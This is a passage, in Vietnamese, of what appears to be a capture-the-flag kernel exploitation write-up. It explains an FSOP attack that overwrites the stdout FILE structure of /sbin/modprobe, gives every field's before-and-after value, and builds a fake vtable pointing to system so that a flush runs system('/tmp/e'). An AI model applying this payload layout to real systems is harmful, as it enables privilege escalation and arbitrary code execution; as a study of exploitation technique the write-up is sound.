   copy_to_user(0x657440, kbuf[0].buf, 0x400)
   → 0x657440 được hiểu trong mm M
   → ghi vào stdout của modprobe

Đến đây, dữ liệu đã được ghi vào `_IO_2_1_stdout_` của modprobe. Phần tiếp theo là cách payload làm cho object này gọi được `system`.

Nếu fsop trong userland bình thường có target là IO_file_all thì trong bài này, target là gì?
Target chính là: `_IO_2_1_stdout_` của `/sbin/modprobe`

Cụ thể là trong bài này, _IO_2_1_stdout_ là đối tượng FILE bị ghi đè bởi fsop_payload:

```c
struct _IO_FILE {
    int _flags;                 // +0x00
                                // trước: 0xfbad2084
                                // sau:   0x706d742f
                                // bytes sau: 2f 74 6d 70 2f 65 00 00
                                // chuỗi tại đầu object là "/tmp/e"

    char *_IO_read_ptr;         // +0x08
                                // trước: 0x0
                                // sau:   0x657430

    char *_IO_read_end;         // +0x10
                                // trước: 0x0
                                // sau:   0x657430

    char *_IO_read_base;        // +0x18
                                // trước: 0x0
                                // sau:   0x657430

    char *_IO_write_base;       // +0x20
                                // trước: 0x0
                                // sau:   0x657430

    char *_IO_write_ptr;        // +0x28
                                // trước: 0x0
                                // sau:   0x657431
                                // fsop_payload[5] += 1

    char *_IO_write_end;        // +0x30
                                // trước: 0x0
                                // sau:   0x657430

    char *_IO_buf_base;         // +0x38
                                // trước: 0x0
                                // sau:   0x657430

    char *_IO_buf_end;          // +0x40
                                // trước: 0x0
                                // sau:   0x657430

    char *_IO_save_base;        // +0x48
                                // trước: 0x0
                                // sau:   0x0

    char *_IO_backup_base;      // +0x50
                                // trước: 0x0
                                // sau:   0x0

    char *_IO_save_end;         // +0x58
                                // trước: 0x0
                                // sau:   0x0

    struct _IO_marker *_markers; // +0x60
                                // trước: 0x0
                                // sau:   0x0

    struct _IO_FILE *_chain;    // +0x68
                                // trước: 0x657620
                                // sau:   0x657620

    int _fileno;                // +0x70
                                // trước: 1
                                // sau:   1

    int _flags2;                // +0x74
                                // trước: 0x0
                                // sau:   0x0

    long _old_offset;           // +0x78
                                // trước: -1
                                // sau:   -1

    unsigned short _cur_column; // +0x80
                                // trước: 0
                                // sau:   0

    signed char _vtable_offset;  // +0x82
                                // trước: 0
                                // sau:   0

    char _shortbuf[1];          // +0x83
                                // trước: 0
                                // sau:   0

    void *_lock;                // +0x88
                                // trước: 0x65f4d0
                                // sau:   0x65f4d0

    long _offset;               // +0x90
                                // trước: -1
                                // sau:   -1

    void *_codecvt;             // +0x98
                                // trước: 0x0
                                // sau:   0x0

    void *_wide_data;           // +0xa0
                                // trước: 0x657520
                                // sau:   0x657520

    struct _IO_FILE *_freeres_list; // +0xa8
                                // trước: 0x0
                                // sau:   0x0

    void *_freeres_buf;         // +0xb0
                                // trước: 0x0
                                // sau:   0x0

    size_t __pad5;              // +0xb8
                                // trước: 0x0
                                // sau:   0x0

    int _mode;                  // +0xc0
                                // trước: 0
                                // sau:   -1

    char _unused2[20];          // +0xc4
                                // trước: 20 byte zero
                                // sau:   ff ff ff ff
                                //        00 00 00 00 00 00 00 00
                                //        00 00 00 00 00 00 00 00
                                //        00 00 00 00
};
```
struct thật của `_IO_2_1_stdout_`:
```c
struct _IO_FILE_plus {
    struct _IO_FILE file;

    const struct _IO_jump_t *vtable; // +0xd8
                                     // trước: 0x653e70
                                     // sau:   0x657520
};
```


Fake vtable bị ghi đè thành:

```c
struct _IO_jump_t {
    size_t __dummy;              // +0x00 -> 0x425580 = system
    size_t __dummy2;             // +0x08 -> 0x425580 = system

    void (*__finish)(void *);    // +0x10 -> 0x425580 = system
    int (*__overflow)(void *, int); // +0x18 -> 0x425580 = system

    int (*__underflow)(void *);  // +0x20 -> 0x425580 = system
    int (*__uflow)(void *);      // +0x28 -> 0x425580 = system
    int (*__pbackfail)(void *, int); // +0x30 -> 0x425580 = system

    size_t (*__xsputn)(void *, const char *, size_t); // +0x38 -> system
    size_t (*__xsgetn)(void *, char *, size_t);        // +0x40 -> system

    void (*__seekoff)(void *, long, int, int); // +0x48 -> system
    void (*__seekpos)(void *, long, int);      // +0x50 -> system
    void (*__setbuf)(void *, char *, int);     // +0x58 -> system
    int (*__sync)(void *);                     // +0x60 -> system
    int (*__doallocate)(void *);               // +0x68 -> system
    ssize_t (*__read)(void *, char *, size_t); // +0x70 -> system
    ssize_t (*__write)(void *, const char *, size_t); // +0x78 -> system
    long (*__seek)(void *, long, int);         // +0x80 -> system
    int (*__close)(void *);                    // +0x88 -> system
    int (*__stat)(void *, void *);             // +0x90 -> system
    int (*__showmanyc)(void *);                // +0x98 -> system
    void (*__imbue)(void *);                   // +0xa0 -> system
};
```

fsop_payload không phải chỉ là một dãy số ngẫu nhiên. Mỗi giá trị 8 byte trong payload sẽ ghi đè lên một field tương ứng trong `_IO_FILE_plus`. Các field quan trọng được đưa về trạng thái:

```c
_IO_write_base       = 0x657430;
_IO_write_ptr        = 0x657431;
_IO_FILE_plus.vtable = 0x657520;
```

`_IO_write_ptr` lớn hơn `_IO_write_base`, nên khi `_IO_flush_all()` duyệt qua stdout, nó hiểu là stdout đang có dữ liệu cần xử lý. Field `vtable` lại trỏ tới fake vtable, trong đó `__overflow` trỏ tới `system`. Phần đầu của object chứa chuỗi `/tmp/e`, nên lời gọi này trở thành `system("/tmp/e")`.

__overflow nằm tại vtable + 0x18, nên khi _IO_flush_all() gọi overflow, nó thực hiện:
```c
system(stdout_object); //system("/tmp/e");
```
